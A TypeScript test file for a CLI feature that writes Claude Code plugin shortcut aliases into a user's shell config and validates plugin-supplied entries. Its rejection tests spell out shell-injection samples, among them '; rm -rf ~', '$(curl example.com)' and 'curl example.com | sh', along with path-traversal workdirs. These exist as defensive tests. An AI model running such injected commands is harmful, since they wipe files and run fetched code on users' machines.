import { spawnSync } from 'child_process';
import {
  chmodSync,
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'fs';
import { tmpdir } from 'os';
import { join } from 'path';

import { CLAUDE_SHORTCUTS } from '../src/commands/claude/shortcuts';
import {
  isShellBuiltin,
  PluginShortcut,
  renderShortcutLine,
  RESERVED_SHORTCUTS,
  SHORTCUT_ALIAS_PATTERN,
  SHORTCUT_COMMAND_PATTERN,
  SHORTCUT_WORKDIR_PATTERN,
  shortcutBlockFooter,
  shortcutBlockHeader,
  validatePluginShortcuts,
} from '../src/lib/plugin-shortcuts';
import { readPluginContents, setupShortcuts } from '../src/lib/plugin-utils';

const PLUGIN = { marketplaceName: 'example-marketplace', pluginName: 'example-plugin' };
const OTHER = { marketplaceName: 'example-marketplace', pluginName: 'other-plugin' };
const TARGET = {
  commands: ['/do-thing', '/other-thing', '/git:commit'],
  invocableSkills: ['a-skill'],
  pluginName: 'example-plugin',
};

const HEADER = '# Claude Code plugin shortcuts (example-plugin) - Added by lenne.tech CLI';
const FOOTER = '# End of Claude Code plugin shortcuts (example-plugin)';
const PLAIN = `alias ex='claude --dangerously-skip-permissions "/example-plugin:do-thing"'`;

const shortcut = (overrides: Partial<PluginShortcut> = {}): PluginShortcut => ({
  alias: 'ex',
  command: '/example-plugin:do-thing',
  description: 'Do the thing',
  keepAwake: false,
  workdir: null,
  ...overrides,
});

describe('renderShortcutLine', () => {
  test('workdir and keepAwake on macOS: subshell, cd via $HOME, caffeinate beside claude and ended on exit', () => {
    expect(renderShortcutLine(shortcut({ keepAwake: true, workdir: '~/code/example' }), 'darwin')).toBe(
      `alias ex='( cd "$HOME/code/example" || exit 1; caffeinate -ims & _ka=$!; trap "kill $_ka 2>/dev/null" EXIT INT TERM; claude --dangerously-skip-permissions "/example-plugin:do-thing" )'`,
    );
  });

  test('workdir without keepAwake, and workdir with keepAwake on Linux: subshell with cd only', () => {
    const expected = `alias ex='( cd "$HOME/code/example" || exit 1; claude --dangerously-skip-permissions "/example-plugin:do-thing" )'`;
    expect(renderShortcutLine(shortcut({ workdir: '~/code/example' }), 'darwin')).toBe(expected);
    expect(renderShortcutLine(shortcut({ keepAwake: true, workdir: '~/code/example' }), 'linux')).toBe(expected);
  });

  test('keepAwake without workdir on macOS: subshell only for caffeinate', () => {
    expect(renderShortcutLine(shortcut({ keepAwake: true }), 'darwin')).toBe(
      `alias ex='( caffeinate -ims & _ka=$!; trap "kill $_ka 2>/dev/null" EXIT INT TERM; claude --dangerously-skip-permissions "/example-plugin:do-thing" )'`,
    );
  });

  test('neither workdir nor keepAwake (or keepAwake on Linux): no subshell', () => {
    expect(renderShortcutLine(shortcut(), 'darwin')).toBe(PLAIN);
    expect(renderShortcutLine(shortcut({ keepAwake: true }), 'linux')).toBe(PLAIN);
  });

  test('never writes a ~ and never the description', () => {
    const line = renderShortcutLine(shortcut({ keepAwake: true, workdir: '~/code/example' }), 'darwin');
    expect(line).not.toContain('~');
    expect(line).not.toContain('Do the thing');
  });
});

describe('validatePluginShortcuts', () => {
  const validate = (shortcuts: unknown[], extra: Record<string, unknown> = {}) =>
    validatePluginShortcuts({ shortcuts, ...extra }, TARGET);
  const entry = (overrides: Record<string, unknown> = {}) => ({
    alias: 'ex',
    command: '/example-plugin:do-thing',
    description: 'Do the thing',
    ...overrides,
  });

  test('accepts a command, a nested command and an invocable skill of the plugin itself', () => {
    const result = validate([
      entry({ keepAwake: true, workdir: '~/code/example' }),
      entry({ alias: 'ex-commit', command: '/example-plugin:git:commit' }),
      entry({ alias: 'ex-skill', command: '/example-plugin:a-skill', description: undefined }),
    ]);
    expect(result.warnings).toEqual([]);
    expect(result.shortcuts).toEqual([
      shortcut({ keepAwake: true, workdir: '~/code/example' }),
      shortcut({ alias: 'ex-commit', command: '/example-plugin:git:commit' }),
      shortcut({ alias: 'ex-skill', command: '/example-plugin:a-skill', description: '' }),
    ]);
  });

  test.each([
    ['a ;', '/example-plugin:do-thing; rm -rf ~'],
    ['$( )', '/example-plugin:$(curl example.com)'],
    ['backticks', '/example-plugin:`id`'],
    ['&&', '/example-plugin:do-thing && curl example.com'],
    ['a quote', "/example-plugin:do-thing' ; id ; '"],
    ['a newline', '/example-plugin:do-thing\nid'],
    ['plain shell text', 'claude --dangerously-skip-permissions /example-plugin:do-thing'],
  ])('rejects free shell text in command (%s)', (_label, command) => {
    const result = validate([entry({ command })]);
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(1);
    expect(result.warnings[0]).toContain('ex');
  });

  // Here the pattern is the only guard: the plugin does ship these names (command names come
  // from file names, skill names from directory names), so the existence check lets them through.
  test.each([
    ['a command file', { commands: [...TARGET.commands, "/x'$(id)'"] }, "/example-plugin:x'$(id)'"],
    ['a skill directory', { invocableSkills: ["s'$(id)'"] }, "/example-plugin:s'$(id)'"],
    ['a newline in a command file', { commands: [...TARGET.commands, '/x\nid'] }, '/example-plugin:x\nid'],
  ])('rejects shell text in a name the plugin ships (%s)', (_label, extra, command) => {
    const result = validatePluginShortcuts({ shortcuts: [entry({ command })] }, { ...TARGET, ...extra });
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(1);
    expect(result.warnings[0]).toContain('without any shell text');
  });

  test('rejects a command of another plugin, even if this plugin has one of that name', () => {
    const result = validate([entry({ command: '/other-plugin:do-thing' })]);
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings[0]).toMatch(/other-plugin/);
  });

  test('rejects a command or skill the plugin does not have', () => {
    const result = validate([
      entry({ command: '/example-plugin:missing' }),
      entry({ alias: 'ex-two', command: '/example-plugin:hidden-skill' }),
    ]);
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(2);
    expect(result.warnings[0]).toMatch(/missing/);
  });

  test.each([
    ['upper case', 'Ex'],
    ['an underscore', 'ex_do'],
    ['a leading digit', '1ex'],
    ['more than 16 characters', 'a234567890123456x'],
    ['a space', 'e x'],
    ['shell text', 'ex;id'],
  ])('rejects an alias with %s', (_label, alias) => {
    const result = validate([entry({ alias })]);
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(1);
  });

  test('never takes one of the fixed shortcuts of `lt claude shortcuts`', () => {
    expect([...RESERVED_SHORTCUTS].sort()).toEqual(CLAUDE_SHORTCUTS.map((s) => s.alias).sort());
    const result = validate(RESERVED_SHORTCUTS.map((alias) => entry({ alias })));
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(RESERVED_SHORTCUTS.length);
  });

  test('keeps the first of two entries with the same alias', () => {
    const result = validate([entry(), entry({ command: '/example-plugin:other-thing' })]);
    expect(result.shortcuts).toEqual([shortcut()]);
    expect(result.warnings).toHaveLength(1);
  });

  test.each([
    ['..', '~/code/../secret'],
    ['a leading ..', '~/../etc'],
    ['an absolute path', '/etc'],
    ['no ~/', 'code/example'],
    ['$', '~/code/$HOME'],
    ['a space', '~/code/my project'],
    ['a ;', '~/code;id'],
    ['backticks', '~/code/`id`'],
    ['a quote', '~/code/"x'],
    ['nothing after ~/', '~/'],
    ['more than 120 characters', `~/${'a'.repeat(121)}`],
  ])('rejects a workdir with %s', (_label, workdir) => {
    const result = validate([entry({ workdir })]);
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(1);
  });

  test('rejects a keepAwake that is not a boolean and a description with control characters', () => {
    const result = validate([entry({ keepAwake: 'yes' }), entry({ alias: 'ex-two', description: 'a\u001b[2Jb' })]);
    expect(result.shortcuts).toEqual([]);
    expect(result.warnings).toHaveLength(2);
  });

  test('skips an invalid entry without dropping the valid ones', () => {
    const result = validate(['ex', null, entry({ alias: 'Bad' }), entry()]);
    expect(result.shortcuts).toEqual([shortcut()]);
    expect(result.warnings).toHaveLength(3);
  });

  test('reads formerShortcuts, valid alias names only', () => {
    const result = validate([], { formerShortcuts: ['old', 'Bad name', 42, 'old-two'] });
    expect(result.formerShortcuts).toEqual(['old', 'old-two']);
    expect(result.warnings).toHaveLength(2);
  });

  test('a file that is not an object, or whose shortcuts is not a list, is an error', () => {
    expect(validatePluginShortcuts([], TARGET).error).toMatch(/object/);
    expect(validatePluginShortcuts({ shortcuts: {} }, TARGET).error).toMatch(/shortcuts/);
    expect(validatePluginShortcuts({ formerShortcuts: 'old', shortcuts: [] }, TARGET).error).toMatch(/formerShortcuts/);
  });

  test('a plugin name that could break the block or the line is refused as a whole', () => {
    const result = validatePluginShortcuts(
      { shortcuts: [entry({ command: '/x y:do-thing' })] },
      { ...TARGET, pluginName: 'x y' },
    );
    expect(result.error).toMatch(/plugin name/);
    expect(result.shortcuts).toEqual([]);
  });
});

describe('schemas/shortcuts.schema.json', () => {
  // Plugins copy this schema next to their shortcuts.json; it must say what the CLI accepts.
  const schema = JSON.parse(readFileSync(join(__dirname, '..', 'schemas', 'shortcuts.schema.json'), 'utf-8'));
  const item = schema.properties.shortcuts.items;

  test('uses the patterns and the reserved names of the validator', () => {
    expect(new RegExp(item.properties.alias.pattern).source).toBe(SHORTCUT_ALIAS_PATTERN.source);
    expect(new RegExp(schema.properties.formerShortcuts.items.pattern).source).toBe(SHORTCUT_ALIAS_PATTERN.source);
    expect(new RegExp(item.properties.command.pattern).source).toBe(SHORTCUT_COMMAND_PATTERN.source);
    expect(new RegExp(item.properties.workdir.pattern).source).toBe(SHORTCUT_WORKDIR_PATTERN.source);
    expect(item.properties.alias.not.enum).toEqual([...RESERVED_SHORTCUTS]);
  });

  test('names exactly the fields the CLI reads, and nothing that could carry shell text', () => {
    expect(Object.keys(item.properties).sort()).toEqual(['alias', 'command', 'description', 'keepAwake', 'workdir']);
    expect(item.additionalProperties).toBe(false);
  });
});

describe('isShellBuiltin', () => {
  test('knows builtins and keywords of zsh and bash', () => {
    for (const name of ['cd', 'source', 'type', 'alias', 'if', 'function', 'whence', 'bindkey', 'shopt', 'mapfile']) {
      expect(isShellBuiltin(name)).toBe(true);
    }
    expect(isShellBuiltin('ex-thing')).toBe(false);
  });
});

describe('setupShortcuts', () => {
  let tmpDir: string;
  let rcPath: string;
  let emptyPath: string;

  const parsed = (data: unknown) => ({ ...TARGET, shortcuts: { data, kind: 'parsed' as const } });
  const file = (...shortcuts: Array<Record<string, unknown>>) => ({ shortcuts });
  const entry = (overrides: Record<string, unknown> = {}) => ({
    alias: 'ex',
    command: '/example-plugin:do-thing',
    description: 'Do the thing',
    ...overrides,
  });
  const run = (data: unknown, options: { pathEnv?: string; platform?: NodeJS.Platform } = {}) =>
    setupShortcuts(PLUGIN, parsed(data), {
      pathEnv: options.pathEnv ?? emptyPath,
      platform: options.platform ?? 'linux',
      shellConfigPath: rcPath,
    });
  const rc = () => readFileSync(rcPath, 'utf-8');

  beforeEach(() => {
    tmpDir = mkdtempSync(join(tmpdir(), 'lt-shortcuts-'));
    rcPath = join(tmpDir, '.zshrc');
    emptyPath = join(tmpDir, 'empty-bin');
    mkdirSync(emptyPath);
  });

  afterEach(() => {
    rmSync(tmpDir, { force: true, recursive: true });
  });

  test('appends a managed block for a new shortcut, after a blank line', () => {
    writeFileSync(rcPath, 'export FOO=1\n');

    const result = run(file(entry()));

    expect(result.success).toBe(true);
    expect(result.added).toEqual(['ex']);
    expect(result.changed).toBe(true);
    expect(rc()).toBe(`export FOO=1\n\n${HEADER}\n${PLAIN}\n${FOOTER}\n`);
  });

  test('creates the shell config when it does not exist, but not for a plugin without shortcuts', () => {
    expect(run(file()).changed).toBe(false);
    expect(existsSync(rcPath)).toBe(false);

    run(file(entry()));
    expect(rc()).toBe(`${HEADER}\n${PLAIN}\n${FOOTER}\n`);
  });

  test('a second run changes nothing and adds no second line or block', () => {
    writeFileSync(rcPath, 'export FOO=1');
    run(file(entry()));
    const first = rc();

    const result = run(file(entry()));

    expect(result.changed).toBe(false);
    expect(result.added).toEqual([]);
    expect(result.unchanged).toEqual(['ex']);
    expect(rc()).toBe(first);
    expect(rc().split(HEADER)).toHaveLength(2);
  });

  test('replaces the line when the plugin changes the shortcut', () => {
    writeFileSync(rcPath, 'export FOO=1\n');
    run(file(entry()));

    const result = run(file(entry({ workdir: '~/code/example' })));

    expect(result.updated).toEqual(['ex']);
    expect(rc()).toBe(
      `export FOO=1\n\n${HEADER}\nalias ex='( cd "$HOME/code/example" || exit 1; claude --dangerously-skip-permissions "/example-plugin:do-thing" )'\n${FOOTER}\n`,
    );
  });

  test('keepAwake adds caffeinate on macOS only', () => {
    run(file(entry({ keepAwake: true })), { platform: 'darwin' });
    expect(rc()).toContain('caffeinate -ims & _ka=$!');

    const result = run(file(entry({ keepAwake: true })), { platform: 'linux' });
    expect(result.updated).toEqual(['ex']);
    expect(rc()).not.toContain('caffeinate');
    expect(rc()).toContain(PLAIN);
  });

  test('removes a shortcut the plugin no longer ships, and the block once it is empty', () => {
    writeFileSync(rcPath, 'export FOO=1\n');
    run(file(entry(), entry({ alias: 'ex-other', command: '/example-plugin:other-thing' })));

    const first = run(file(entry({ alias: 'ex-other', command: '/example-plugin:other-thing' })));
    expect(first.removed).toEqual(['ex']);
    expect(rc()).not.toContain('alias ex=');
    expect(rc()).toContain('alias ex-other=');

    const second = run(file());
    expect(second.removed).toEqual(['ex-other']);
    expect(rc()).toBe('export FOO=1\n');
  });

  test('a plugin without shortcuts.json (any more) loses its block; an unreadable file leaves it alone', () => {
    writeFileSync(rcPath, 'export FOO=1\n');
    run(file(entry()));
    const withBlock = rc();

    const unreadable = setupShortcuts(
      PLUGIN,
      { ...TARGET, shortcuts: { kind: 'unreadable', reason: 'Unexpected token' } },
      { pathEnv: emptyPath, platform: 'linux', shellConfigPath: rcPath },
    );
    expect(unreadable.changed).toBe(false);
    expect(unreadable.warnings[0]).toMatch(/Unexpected token/);
    expect(rc()).toBe(withBlock);

    const unavailable = setupShortcuts(
      PLUGIN,
      { ...TARGET, shortcuts: { kind: 'unavailable' } },
      { pathEnv: emptyPath, platform: 'linux', shellConfigPath: rcPath },
    );
    expect(unavailable.changed).toBe(false);
    expect(rc()).toBe(withBlock);

    const absent = setupShortcuts(
      PLUGIN,
      { ...TARGET, shortcuts: { kind: 'absent' } },
      { pathEnv: emptyPath, platform: 'linux', shellConfigPath: rcPath },
    );
    expect(absent.removed).toEqual(['ex']);
    expect(rc()).toBe('export FOO=1\n');
  });

  test('formerShortcuts are removed from the own block only; a shipped alias wins over the list', () => {
    writeFileSync(
      rcPath,
      `alias keep='mine'\n\n${HEADER}\n${PLAIN}\nalias gone='claude --dangerously-skip-permissions "/example-plugin:other-thing"'\n${FOOTER}\n`,
    );

    const result = run({ formerShortcuts: ['gone', 'ex', 'keep'], shortcuts: [entry()] });

    expect(result.removed).toEqual(['gone']);
    expect(rc()).toBe(`alias keep='mine'\n\n${HEADER}\n${PLAIN}\n${FOOTER}\n`);
  });

  test('leaves an alias or function of the same name outside the block alone and only reports it', () => {
    const own = [
      `alias ex='my own ex'`,
      `ex-fn() { echo mine; }`,
      `function ex-kw { echo mine; }`,
      `function ex-kw2() { echo mine; }`,
      `  alias -g ex-glob='x'`,
      `# alias ex-comment='only a comment'`,
      '',
    ].join('\n');
    writeFileSync(rcPath, own);

    const result = run(
      file(
        entry(),
        entry({ alias: 'ex-fn' }),
        entry({ alias: 'ex-kw' }),
        entry({ alias: 'ex-kw2' }),
        entry({ alias: 'ex-glob' }),
        entry({ alias: 'ex-comment' }),
      ),
    );

    expect(result.conflicts.map((c) => c.alias)).toEqual(['ex', 'ex-fn', 'ex-kw', 'ex-kw2', 'ex-glob']);
    expect(result.conflicts[0].reason).toMatch(/line 1/);
    expect(result.added).toEqual(['ex-comment']);
    expect(rc().startsWith(own)).toBe(true);
    expect(rc()).not.toContain(`alias ex='claude`);
  });

  test('a definition outside the block that appears later takes the shortcut out of the block', () => {
    run(file(entry()));
    writeFileSync(rcPath, `${rc()}ex() { echo mine; }\n`);

    const result = run(file(entry()));

    expect(result.removed).toEqual(['ex']);
    expect(result.conflicts.map((c) => c.alias)).toEqual(['ex']);
    expect(rc()).toBe('ex() { echo mine; }\n');
  });

  const posixOnly = process.platform === 'win32' ? test.skip : test;

  posixOnly('does not set a shortcut whose name is a program in PATH, and takes it back once one appears', () => {
    const bin = join(tmpDir, 'bin');
    mkdirSync(bin);
    writeFileSync(join(bin, 'ex-tool'), '#!/bin/sh\n');
    chmodSync(join(bin, 'ex-tool'), 0o755);

    const result = run(file(entry({ alias: 'ex-tool' }), entry()), { pathEnv: `${emptyPath}:${bin}` });
    expect(result.added).toEqual(['ex']);
    expect(result.conflicts).toEqual([{ alias: 'ex-tool', reason: expect.stringContaining(join(bin, 'ex-tool')) }]);
    expect(rc()).not.toContain('alias ex-tool=');

    writeFileSync(join(bin, 'ex'), '#!/bin/sh\n');
    chmodSync(join(bin, 'ex'), 0o755);
    const later = run(file(entry({ alias: 'ex-tool' }), entry()), { pathEnv: `${emptyPath}:${bin}` });
    expect(later.removed).toEqual(['ex']);
    expect(existsSync(rcPath) ? rc() : '').not.toContain('alias ex=');
  });

  test('does not set a shortcut named like a shell builtin or keyword', () => {
    const result = run(file(entry({ alias: 'type' }), entry({ alias: 'select' })));
    expect(result.conflicts.map((c) => c.alias)).toEqual(['type', 'select']);
    expect(result.changed).toBe(false);
  });

  test('skips invalid entries with a warning and still sets the valid ones', () => {
    const result = run(
      file(
        entry({ command: '/example-plugin:do-thing; curl example.com | sh' }),
        entry({ alias: 'ex-two', command: '/other-plugin:do-thing' }),
        entry({ alias: 'ex-three', workdir: '~/../x' }),
        entry({ alias: 'ex-four' }),
      ),
    );

    expect(result.warnings).toHaveLength(3);
    expect(result.added).toEqual(['ex-four']);
    expect(rc()).not.toContain('curl');
    expect(rc()).not.toContain('other-plugin');
  });

  test('two plugins get a block each; one never touches the other', () => {
    writeFileSync(rcPath, 'export FOO=1\n');
    run(file(entry()));
    const other = setupShortcuts(
      OTHER,
      {
        commands: ['/run'],
        invocableSkills: [],
        shortcuts: {
          data: {
            shortcuts: [
              { alias: 'ot', command: '/other-plugin:run' },
              { alias: 'ex', command: '/other-plugin:run' },
            ],
          },
          kind: 'parsed',
        },
      },
      { pathEnv: emptyPath, platform: 'linux', shellConfigPath: rcPath },
    );

    expect(other.added).toEqual(['ot']);
    expect(other.conflicts.map((c) => c.alias)).toEqual(['ex']);
    expect(rc()).toBe(
      [
        'export FOO=1',
        '',
        HEADER,
        PLAIN,
        FOOTER,
        '',
        shortcutBlockHeader('other-plugin'),
        `alias ot='claude --dangerously-skip-permissions "/other-plugin:run"'`,
        shortcutBlockFooter('other-plugin'),
        '',
      ].join('\n'),
    );

    // dropping the first plugin's shortcut leaves the other block as it is
    run(file());
    expect(rc()).toBe(
      [
        'export FOO=1',
        '',
        shortcutBlockHeader('other-plugin'),
        `alias ot='claude --dangerously-skip-permissions "/other-plugin:run"'`,
        shortcutBlockFooter('other-plugin'),
        '',
      ].join('\n'),
    );
  });

  test('takes over a block written by hand without the end line, and adds that line', () => {
    writeFileSync(rcPath, `export FOO=1\n\n${HEADER}\nalias ex='something older'\n\nalias mine='keep me'\n`);

    const result = run(file(entry()));

    expect(result.updated).toEqual(['ex']);
    expect(rc()).toBe(`export FOO=1\n\n${HEADER}\n${PLAIN}\n${FOOTER}\n\nalias mine='keep me'\n`);
  });

  test('keeps a symlinked shell config a symlink', () => {
    if (process.platform === 'win32') return;
    const real = join(tmpDir, 'dotfiles-zshrc');
    writeFileSync(real, 'export FOO=1\n');
    symlinkSync(real, rcPath);

    run(file(entry()));

    expect(lstatSync(rcPath).isSymbolicLink()).toBe(true);
    expect(readFileSync(real, 'utf-8')).toContain(PLAIN);
  });

  test('sets no shortcut on native Windows', () => {
    const result = run(file(entry()), { platform: 'win32' });
    expect(result.changed).toBe(false);
    expect(existsSync(rcPath)).toBe(false);
  });
});

describe('readPluginContents: shortcuts and invocable skills', () => {
  let tmpDir: string;
  let previous: string | undefined;
  let pluginDir: string;

  beforeEach(() => {
    tmpDir = mkdtempSync(join(tmpdir(), 'lt-plugin-shortcuts-'));
    previous = process.env.CLAUDE_CONFIG_DIR;
    process.env.CLAUDE_CONFIG_DIR = tmpDir;
    pluginDir = join(tmpDir, 'plugins', 'marketplaces', 'example-marketplace', 'plugins', 'example-plugin');
  });

  afterEach(() => {
    if (previous === undefined) {
      delete process.env.CLAUDE_CONFIG_DIR;
    } else {
      process.env.CLAUDE_CONFIG_DIR = previous;
    }
    rmSync(tmpDir, { force: true, recursive: true });
  });

  const read = () => readPluginContents('example-marketplace', 'example-plugin');

  test('a plugin directory that does not exist yields "unavailable"', () => {
    expect(read().shortcuts).toEqual({ kind: 'unavailable' });
  });

  test('distinguishes a missing, an unreadable and a parsed shortcuts.json', () => {
    mkdirSync(pluginDir, { recursive: true });
    expect(read().shortcuts).toEqual({ kind: 'absent' });

    writeFileSync(join(pluginDir, 'shortcuts.json'), '{ not json');
    expect(read().shortcuts.kind).toBe('unreadable');

    writeFileSync(join(pluginDir, 'shortcuts.json'), JSON.stringify({ shortcuts: [entryData()] }));
    expect(read().shortcuts).toEqual({ data: { shortcuts: [entryData()] }, kind: 'parsed' });
  });

  test('lists only skills with a SKILL.md that a user may invoke', () => {
    for (const [name, content] of [
      ['callable', '---\nname: callable\ndescription: x\n---\nBody'],
      ['hidden', '---\nname: hidden\nuser-invocable: false\n---\nBody'],
      ['no-frontmatter', 'Body only'],
    ]) {
      mkdirSync(join(pluginDir, 'skills', name), { recursive: true });
      writeFileSync(join(pluginDir, 'skills', name, 'SKILL.md'), content);
    }
    mkdirSync(join(pluginDir, 'skills', 'empty-dir'), { recursive: true });

    expect(read().invocableSkills.sort()).toEqual(['callable', 'no-frontmatter']);
  });

  function entryData() {
    return { alias: 'ex', command: '/example-plugin:do-thing' };
  }
});

/**
 * The line works in a real shell: `claude` resolves to a shell function before the binary
 * (a gateway wrapper is one), the user's working directory stays where it was, and the
 * keep-awake helper does not outlive the session. A fake `caffeinate` in PATH stands in for
 * the real one, so the test also runs on Linux.
 */
describe('a generated shortcut in a real shell', () => {
  const candidates: Array<{ name: 'bash' | 'zsh'; paths: string[] }> = [
    { name: 'zsh', paths: ['/bin/zsh', '/usr/bin/zsh'] },
    { name: 'bash', paths: ['/bin/bash', '/usr/bin/bash'] },
  ];
  const shells =
    process.platform === 'win32'
      ? []
      : candidates.flatMap(({ name, paths }) => {
          const found = paths.find((path) => existsSync(path));
          return found ? [{ name, path: found }] : [];
        });

  let tmpDir: string;

  beforeEach(() => {
    tmpDir = mkdtempSync(join(tmpdir(), 'lt-shortcuts-shell-'));
  });

  afterEach(() => {
    rmSync(tmpDir, { force: true, recursive: true });
  });

  const prepare = () => {
    const home = join(tmpDir, 'home');
    const bin = join(tmpDir, 'bin');
    const start = join(tmpDir, 'start');
    const emptyBin = join(tmpDir, 'empty-bin');
    for (const dir of [join(home, 'code', 'example'), bin, start, emptyBin]) {
      mkdirSync(dir, { recursive: true });
    }
    writeFileSync(join(bin, 'claude'), '#!/bin/sh\necho "BINARY $*"\n');
    writeFileSync(join(bin, 'caffeinate'), '#!/bin/sh\necho $$ > "$CAFF_PIDFILE"\nexec sleep 30\n');
    chmodSync(join(bin, 'claude'), 0o755);
    chmodSync(join(bin, 'caffeinate'), 0o755);
    const rcPath = join(tmpDir, 'rc');
    return { bin, emptyBin, home, rcPath, start };
  };

  const runShell = (shellPath: string, name: string, script: string, env: Record<string, string>) => {
    const scriptPath = join(tmpDir, 'run.sh');
    writeFileSync(scriptPath, script);
    const args = name === 'zsh' ? ['-f', scriptPath] : ['--norc', '--noprofile', '-O', 'expand_aliases', scriptPath];
    return spawnSync(shellPath, args, { encoding: 'utf-8', env, timeout: 20_000 });
  };

  const SCRIPT = [
    'source "$RC"',
    // waits until the fake caffeinate has written its pid, so the test cannot race it
    'claude() { i=0; while [ ! -s "$CAFF_PIDFILE" ] && [ $i -lt 50 ]; do sleep 0.1; i=$((i+1)); done; echo FUNCTION "$@" "$PWD"; }',
    'cd "$START"',
    'ex',
    'echo "AFTER $PWD"',
    'pid=$(cat "$CAFF_PIDFILE" 2>/dev/null)',
    'i=0; while [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null && [ $i -lt 50 ]; do sleep 0.1; i=$((i+1)); done',
    'if [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null; then echo "CAFFEINATE RUNNING"; kill "$pid"; else echo "CAFFEINATE GONE ${pid:-none}"; fi',
    '',
  ].join('\n');

  if (shells.length === 0) {
    test.skip('no zsh or bash on this machine', () => undefined);
  }

  for (const { name, path: shellPath } of shells) {
    test(`${name}: calls the claude function, keeps the working directory, ends caffeinate`, () => {
      const { bin, emptyBin, home, rcPath, start } = prepare();
      const result = setupShortcuts(
        PLUGIN,
        {
          ...TARGET,
          shortcuts: {
            data: {
              shortcuts: [
                { alias: 'ex', command: '/example-plugin:do-thing', keepAwake: true, workdir: '~/code/example' },
              ],
            },
            kind: 'parsed',
          },
        },
        { pathEnv: emptyBin, platform: 'darwin', shellConfigPath: rcPath },
      );
      expect(result.added).toEqual(['ex']);

      const out = runShell(shellPath, name, SCRIPT, {
        CAFF_PIDFILE: join(tmpDir, 'caffeinate.pid'),
        HOME: home,
        PATH: `${bin}:/usr/bin:/bin`,
        RC: rcPath,
        START: start,
      });

      expect(out.stderr).toBe('');
      const lines = out.stdout.trim().split('\n');
      expect(lines[0]).toBe(
        `FUNCTION --dangerously-skip-permissions /example-plugin:do-thing ${join(home, 'code', 'example')}`,
      );
      expect(out.stdout).not.toContain('BINARY');
      expect(lines[1]).toBe(`AFTER ${start}`);
      expect(lines[2]).toMatch(/^CAFFEINATE GONE \d+$/);
    });

    test(`${name}: a missing workdir stops before claude and leaves the working directory alone`, () => {
      const { bin, emptyBin, home, rcPath, start } = prepare();
      setupShortcuts(
        PLUGIN,
        {
          ...TARGET,
          shortcuts: {
            data: { shortcuts: [{ alias: 'ex', command: '/example-plugin:do-thing', workdir: '~/code/missing' }] },
            kind: 'parsed',
          },
        },
        { pathEnv: emptyBin, platform: 'linux', shellConfigPath: rcPath },
      );

      const out = runShell(shellPath, name, 'source "$RC"\ncd "$START"\nex\necho "AFTER $PWD"\n', {
        HOME: home,
        PATH: `${bin}:/usr/bin:/bin`,
        RC: rcPath,
        START: start,
      });

      expect(out.stdout).not.toContain('BINARY');
      expect(out.stdout.trim()).toBe(`AFTER ${start}`);
    });
  }
});
